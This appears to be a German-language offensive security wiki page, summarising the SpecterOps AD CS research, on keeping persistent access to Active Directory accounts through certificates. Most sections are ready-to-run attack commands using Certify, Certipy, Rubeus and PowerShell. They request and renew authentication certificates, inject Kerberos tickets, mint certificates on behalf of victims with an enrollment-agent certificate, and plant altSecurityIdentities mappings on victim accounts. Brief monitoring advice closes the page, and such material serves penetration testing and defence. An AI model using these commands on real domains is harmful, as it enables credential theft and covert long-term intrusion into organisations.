# <span class="translation-source-anchor" id="ad-cs-account-persistence"></span>AD-CS-Kontobeständigkeit

{{#include ../../../banners/hacktricks-training.md}}

**Dies ist eine kurze Zusammenfassung der Kapitel zur Kontobeständigkeit aus der hervorragenden Recherche von [https://specterops.io/assets/resources/Certified_Pre-Owned.pdf](https://specterops.io/assets/resources/Certified_Pre-Owned.pdf)**<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="understanding-active-user-credential-theft-with-certificates--persist1"></span>Diebstahl von Anmeldedaten aktiver Benutzer mithilfe von Zertifikaten verstehen – PERSIST1

In einem Szenario, in dem ein Benutzer ein Zertifikat anfordern kann, das die Domänenauthentifizierung ermöglicht, kann ein Angreifer dieses Zertifikat anfordern und stehlen, um sich dauerhaft Zugriff auf ein Netzwerk zu sichern. Standardmäßig erlaubt die Vorlage `User` in Active Directory solche Anforderungen, sie kann jedoch manchmal deaktiviert sein.<sup>[[3]](#references)[[7]](#references)</sup>

Mit [Certify](https://github.com/GhostPack/Certify) oder [Certipy](https://github.com/ly4k/Certipy) können Sie nach aktivierten Vorlagen suchen, die die Clientauthentifizierung erlauben, und anschließend ein Zertifikat anfordern:

```bash
# Enumerate client-auth capable templates
Certify.exe find /clientauth

# Newer Certify 2.0 syntax with filtering to enabled client-auth templates
Certify.exe enum-templates --filter-enabled --filter-client-auth --hide-admins

# Request a user cert from an Enterprise CA (current user context)
Certify.exe request /ca:CA-SERVER\CA-NAME /template:User

# Using Certipy (RPC/DCOM/WebEnrollment supported). Saves a PFX by default
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' -template 'User' -out user.pfx
```

Die Stärke eines Zertifikats liegt darin, dass es die Authentifizierung als der Benutzer ermöglicht, dem es gehört – unabhängig von Passwortänderungen, solange das Zertifikat gültig bleibt.

Sie können PEM in PFX konvertieren und damit ein TGT beziehen:

```bash
# Convert PEM returned by Certify to PFX
openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out cert.pfx

# Use certificate for PKINIT and inject the TGT
Rubeus.exe asktgt /user:john /certificate:C:\Temp\cert.pfx /password:CertPass! /ptt

# Or with Certipy
certipy auth -pfx user.pfx -dc-ip 10.0.0.10
```

> Hinweis: In Kombination mit anderen Techniken (siehe Abschnitte zu THEFT) ermöglicht die zertifikatbasierte Authentifizierung dauerhaften Zugriff, ohne LSASS anzutasten und sogar in nicht erhöhten Kontexten.

## <span class="translation-source-anchor" id="gaining-machine-persistence-with-certificates---persist2"></span>Dauerhaften Zugriff auf Maschinen mit Zertifikaten erlangen – PERSIST2

Wenn ein Angreifer auf einem Host über erhöhte Berechtigungen verfügt, kann er das Computerkonto des kompromittierten Systems mithilfe der standardmäßigen Vorlage `Machine` für ein Zertifikat registrieren. Die Authentifizierung als Computer ermöglicht S4U2Self für lokale Dienste und kann dauerhaften Zugriff auf den Host sichern:<sup>[[3]](#references)[[7]](#references)</sup>

```bash
# Request a machine certificate as SYSTEM
Certify.exe request /ca:dc.theshire.local\theshire-DC-CA /template:Machine /machine

# Authenticate as the machine using the issued PFX
Rubeus.exe asktgt /user:HOSTNAME$ /certificate:C:\Temp\host.pfx /password:Passw0rd! /ptt
```

## <span class="translation-source-anchor" id="extending-persistence-through-certificate-renewal---persist3"></span>Dauerhaften Zugriff durch Zertifikatserneuerung verlängern – PERSIST3

Durch den Missbrauch der Gültigkeits- und Erneuerungszeiträume von Zertifikatvorlagen kann ein Angreifer langfristigen Zugriff aufrechterhalten. Wenn Sie über ein zuvor ausgestelltes Zertifikat und dessen privaten Schlüssel verfügen, können Sie es vor Ablauf erneuern, um ein neues, langlebiges Anmeldemittel zu erhalten, ohne zusätzliche Anforderungsartefakte zu hinterlassen, die dem ursprünglichen Prinzipal zugeordnet sind.<sup>[[3]](#references)[[7]](#references)</sup>

```bash
# Renewal with Certipy (works with RPC/DCOM/WebEnrollment)
# Provide the existing PFX and target the same CA/template when possible
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' \
            -template 'User' -pfx user_old.pfx -renew -out user_renewed.pfx

# Native Windows renewal with certreq
# (use the serial/thumbprint of the cert to renew; reusekeys preserves the keypair)
certreq -enroll -user -cert <SerialOrID> renew [reusekeys]
```

> Praxistipp: Behalten Sie die Gültigkeitsdauer von PFX-Dateien im Besitz des Angreifers im Blick und erneuern Sie sie frühzeitig. Durch die Erneuerung können aktualisierte Zertifikate auch die moderne SID-Zuordnungserweiterung enthalten, sodass sie unter strengeren DC-Zuordnungsregeln weiterhin verwendbar sind (siehe nächster Abschnitt).

## <span class="translation-source-anchor" id="planting-explicit-certificate-mappings-altsecurityidentities--persist4"></span>Explizite Zertifikatzuordnungen (altSecurityIdentities) einrichten – PERSIST4

Wenn Sie Schreibzugriff auf das Attribut `altSecurityIdentities` eines Zielkontos haben, können Sie ein vom Angreifer kontrolliertes Zertifikat explizit diesem Konto zuordnen. Diese Zuordnung bleibt über Passwortänderungen hinweg bestehen und funktioniert bei Verwendung starker Zuordnungsformate auch unter modernen DC-Durchsetzungsregeln.<sup>[[2]](#references)</sup>

Ablauf auf hoher Ebene:

1. Ein Clientauthentifizierungszertifikat beschaffen oder ausstellen, das Sie kontrollieren (z. B. die Vorlage `User` als Sie selbst nutzen).
2. Eine starke Kennung aus dem Zertifikat extrahieren (Issuer+Serial, SKI oder SHA1-PublicKey).
3. Dem Attribut `altSecurityIdentities` des Opfers eine explizite Zuordnung anhand dieser Kennung hinzufügen.
4. Sich mit Ihrem Zertifikat authentifizieren; der DC ordnet es dem Opfer über die explizite Zuordnung zu.

Beispiel (PowerShell) mit einer starken Issuer+Serial-Zuordnung:

```powershell
# Example values - reverse the issuer DN and serial as required by AD mapping format
$Issuer  = 'DC=corp,DC=local,CN=CORP-DC-CA'
$SerialR = '1200000000AC11000000002B' # reversed byte order of the serial
$Map     = "X509:<I>$Issuer<SR>$SerialR"

# Add mapping to victim. Requires rights to write altSecurityIdentities on the object
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
```

Anschließend mit Ihrer PFX-Datei authentifizieren. Certipy bezieht direkt ein TGT:

```bash
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10

# If PKINIT is unavailable on the DC, reuse the same persisted cert via Schannel/LDAPS
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell
```

### <span class="translation-source-anchor" id="building-strong-altsecurityidentities-mappings"></span>Starke `altSecurityIdentities`-Zuordnungen erstellen

In der Praxis lassen sich die starken Zuordnungsformate **Aussteller+Seriennummer** und **SKI** am einfachsten aus einem Zertifikat erstellen, das sich im Besitz eines Angreifers befindet. Das ist ab dem **11. Februar 2025** relevant, wenn DCs standardmäßig **Full Enforcement** verwenden und schwache Zuordnungen nicht mehr zuverlässig sind.<sup>[[1]](#references)</sup>

```bash
# Extract issuer, serial and SKI from a cert/PFX
openssl pkcs12 -in attacker_user.pfx -clcerts -nokeys -out attacker_user.crt
openssl x509 -in attacker_user.crt -noout -issuer -serial -ext subjectKeyIdentifier
```

```powershell
# Example strong SKI mapping for a user or computer object
$Map = 'X509:<SKI>9C4D7E8A1B2C3D4E5F60718293A4B5C6D7E8F901'
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
# Set-ADComputer -Identity 'WS01$' -Add @{altSecurityIdentities=$Map}
```

Hinweise
- Verwenden Sie ausschließlich starke Zuordnungstypen: `X509IssuerSerialNumber`, `X509SKI` oder `X509SHA1PublicKey`. Schwache Formate (Betreff/Aussteller, nur Betreff, RFC822-E-Mail-Adresse) sind veraltet und können durch DC-Richtlinien blockiert werden.
- Die Zuordnung funktioniert sowohl für **Benutzer-** als auch für **Computerobjekte** . Schreibzugriff auf `altSecurityIdentities` eines Computerkontos genügt daher, um sich als dieser Rechner dauerhaft festzusetzen.
- Die Zertifikatskette muss zu einer Stammzertifizierungsstelle führen, der der DC vertraut. Unternehmenszertifizierungsstellen in NTAuth gelten üblicherweise als vertrauenswürdig; manche Umgebungen vertrauen auch öffentlichen Zertifizierungsstellen.
- Die Schannel-Authentifizierung bleibt für die dauerhafte Zugriffssicherung nützlich, selbst wenn PKINIT fehlschlägt, weil dem DC die Smart Card Logon EKU fehlt oder er `KDC_ERR_PADATA_TYPE_NOSUPP` zurückgibt.

#### <span class="translation-source-anchor" id="2025-issuersid-explicit-mappings"></span>Explizite `Issuer/SID`-Zuordnungen ab 2025

Auf mit dem Sicherheitsupdate vom **9. September 2025** gepatchten Domänencontrollern mit **Windows Server 2022 oder höher** hat Microsoft ein weiteres starkes explizites Zuordnungsformat eingeführt. Es eignet sich besonders gut zur dauerhaften Zugriffssicherung, da es eine erneute Zertifikatsausstellung durch dieselbe Zertifizierungsstelle übersteht:<sup>[[6]](#references)</sup>

```powershell
# Same issuer formatting rules as Issuer+Serial
$Issuer = 'DC=corp,DC=local,CN=CORP-DC-CA'
$SID    = 'S-1-5-21-1111111111-2222222222-3333333333-1105'
$Map    = "X509:<I>$Issuer<SID>$SID"
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
```

Im Betrieb unterscheidet sich dieses Format von den älteren starken Formaten:
- `Issuer+Serial` bindet **ein ganz bestimmtes Zertifikat**.
- `SKI` / `SHA1-PUKEY` bindet **ein bestimmtes Schlüsselpaar**.
- `Issuer/SID` bindet die **ausstellende Zertifizierungsstelle + Ziel-SID**. Dadurch funktionieren erneuerte oder erneut ausgestellte Zertifikate derselben Zertifizierungsstelle weiterhin, ohne dass `altSecurityIdentities` geändert werden muss.

Voraussetzungen und Einschränkungen
- Das für die Anmeldung vorgelegte Zertifikat muss die SID des Zielkontos tatsächlich in der SID-Sicherheitserweiterung enthalten.
- Dieses Format ist für Zertifikate vom Typ `ESC9` / `ESC16`, bei denen die SID-Erweiterung fehlt, nicht hilfreich. Verwenden Sie in diesen Fällen stattdessen `Issuer+Serial`, `SKI` oder `SHA1-PUKEY`.

Weitere Informationen zu schwachen expliziten Zuordnungen und Angriffspfaden finden Sie unter:


{{#ref}}
domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="enrollment-agent-as-persistence--persist5"></span>Enrollment Agent als dauerhafte Zugriffssicherung – PERSIST5

Wenn Sie ein gültiges Zertifikat als Certificate Request Agent/Enrollment Agent erhalten, können Sie nach Belieben neue für die Anmeldung geeignete Zertifikate im Namen von Benutzern ausstellen und die PFX-Datei des Agents als dauerhaften Zugriffsschlüssel offline aufbewahren. Ablauf des Missbrauchs:<sup>[[7]](#references)</sup>

```bash
# Request an Enrollment Agent cert (requires template rights)
Certify.exe request /ca:CA-SERVER\CA-NAME /template:"Certificate Request Agent"

# Mint a user cert on behalf of another principal using the agent PFX
Certify.exe request /ca:CA-SERVER\CA-NAME /template:User \
                   /onbehalfof:CORP\\victim /enrollcert:C:\Temp\agent.pfx /enrollcertpw:AgentPfxPass

# Or with Certipy
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' \
           -template 'User' -on-behalf-of 'CORP/victim' -pfx agent.pfx -out victim_onbo.pfx
```

Um diese dauerhafte Zugriffssicherung zu beseitigen, müssen das Agent-Zertifikat widerrufen oder die Vorlagenberechtigungen entzogen werden.

Hinweise zum Betrieb
- Aktuelle Versionen von `Certipy` unterstützen sowohl `-on-behalf-of` als auch `-renew`. Ein Angreifer mit der PFX-Datei eines Enrollment Agents kann daher Endzertifikate ausstellen und später erneuern, ohne erneut auf das ursprüngliche Zielkonto zugreifen zu müssen.<sup>[[4]](#references)</sup>
- Wenn der Abruf eines TGT per PKINIT nicht möglich ist, kann das resultierende im Auftrag ausgestellte Zertifikat dennoch für die Schannel-Authentifizierung mit `certipy auth -pfx victim_onbo.pfx -dc-ip 10.0.0.10 -ldap-shell` verwendet werden.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="using-persisted-certificates-when-pkinit-fails"></span>Persistierte Zertifikate verwenden, wenn PKINIT fehlschlägt

Wenn der DC kein Zertifikat besitzt, das die Anmeldung mit Smartcard unterstützt, kann die Zertifikatsanmeldung über PKINIT mit `KDC_ERR_PADATA_TYPE_NOSUPP` fehlschlagen. Dadurch wird das Persistenzverfahren **nicht** außer Kraft gesetzt: Dieselbe PFX-Datei lässt sich oft weiterhin für den Schannel-authentifizierten LDAP-Zugriff verwenden.<sup>[[5]](#references)</sup>

```bash
# LDAPS / Schannel shell as the mapped principal
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell

# LDAP StartTLS fallback if 636 is filtered but 389/TLS is reachable
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell -ldap-scheme ldap -ldap-port 389
```

Das ist besonders nach PERSIST4/PERSIST5 nützlich, da du von Linux/macOS aus weiterarbeiten und weitere Verzeichnis-Persistenzaktionen durchführen kannst, etwa [Shadow Credentials](../acl-persistence-abuse/shadow-credentials.md) einzuschleusen oder beschreibbare Delegierungsattribute zu bearbeiten.

## <span class="translation-source-anchor" id="2025-strong-certificate-mapping-enforcement-impact-on-persistence"></span>Durchsetzung der starken Zertifikatzuordnung 2025: Auswirkungen auf die Persistenz

Mit Microsoft KB5014754 wurde die Durchsetzung der starken Zertifikatzuordnung auf Domänencontrollern eingeführt. Seit dem **11. Februar 2025** verwenden DCs standardmäßig die **vollständige Durchsetzung** für schwache/mehrdeutige Zuordnungen. Seit dem Sicherheitsupdate vom **9. September 2025** unterstützen gepatchte DCs außerdem nicht mehr den alten Fallback im Kompatibilitätsmodus.<sup>[[1]](#references)</sup> Praktische Auswirkungen:

- Zertifikate von vor 2022, denen die SID-Zuordnungserweiterung fehlt, können bei aktivierter vollständiger Durchsetzung auf DCs bei der impliziten Zuordnung fehlschlagen. Angreifer können den Zugriff aufrechterhalten, indem sie entweder Zertifikate über AD CS erneuern (um die SID-Erweiterung zu erhalten) oder eine starke explizite Zuordnung in `altSecurityIdentities` hinterlegen (PERSIST4).
- Explizite Zuordnungen mit starken Formaten (`Issuer+Serial`, `SKI`, `SHA1-PUKEY` und auf modernen DCs `Issuer/SID`) funktionieren weiterhin. Schwache Formate (Issuer/Subject, nur Subject, RFC822) können blockiert werden und sollten für Persistenz vermieden werden.
- Wenn schwache Zuordnungen scheinbar weiterhin funktionieren, solltest du davon ausgehen, dass du auf einen ungepatchten oder anders konfigurierten DC gestoßen bist, und nicht von einem zuverlässigen Persistenzpfad für längere Zeit.
- Ausstellungspfade im Stil von `ESC9` / `ESC16`, bei denen die SID-Erweiterung unterdrückt wird, machen `Issuer/SID` unbrauchbar. Daher sind starke Zuordnungen als Fallback oder die Erneuerung über eine normale Vorlage die praktisch umsetzbaren Persistenzoptionen.

Administratoren sollten Folgendes überwachen und entsprechende Warnmeldungen einrichten:
- Änderungen an `altSecurityIdentities` sowie Ausstellung/Erneuerung von Enrollment-Agent- und Benutzerzertifikaten.
- CA-Ausstellungsprotokolle auf Anfragen im Auftrag anderer und ungewöhnliche Erneuerungsmuster.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Microsoft Support – KB5014754: Änderungen bei der zertifikatbasierten Authentifizierung auf Windows-Domänencontrollern](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [2] [SpecterOps – ADCS-ESC14-Missbrauchstechnik](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [3] [GhostPack/Certify-Wiki – Techniken zur Kontopersistenz](https://github.com/GhostPack/Certify/wiki/2-%E2%80%90-Account-Persistence-Techniques)
- [4] [Certipy-Wiki – Befehlsreferenz](https://github.com/ly4k/Certipy/wiki/08-%E2%80%90-Command-Reference)
- [5] [Almond Offensive Security – Authentifizierung mit Zertifikaten, wenn PKINIT nicht unterstützt wird](https://offsec.almond.consulting/authenticating-with-certificates-when-pkinit-is-not-supported.html)
- [6] [Microsoft Community Hub – Einführung einer neuen Issuer/SID-AltSecID](https://techcommunity.microsoft.com/blog/publicsectorblog/introducing-a-new-issuersid-altsecid/4454231)
- [7] [SpecterOps – Certified Pre-Owned: Missbrauch der Active Directory Certificate Services](https://specterops.io/assets/resources/Certified_Pre-Owned.pdf)

{{#include ../../../banners/hacktricks-training.md}}
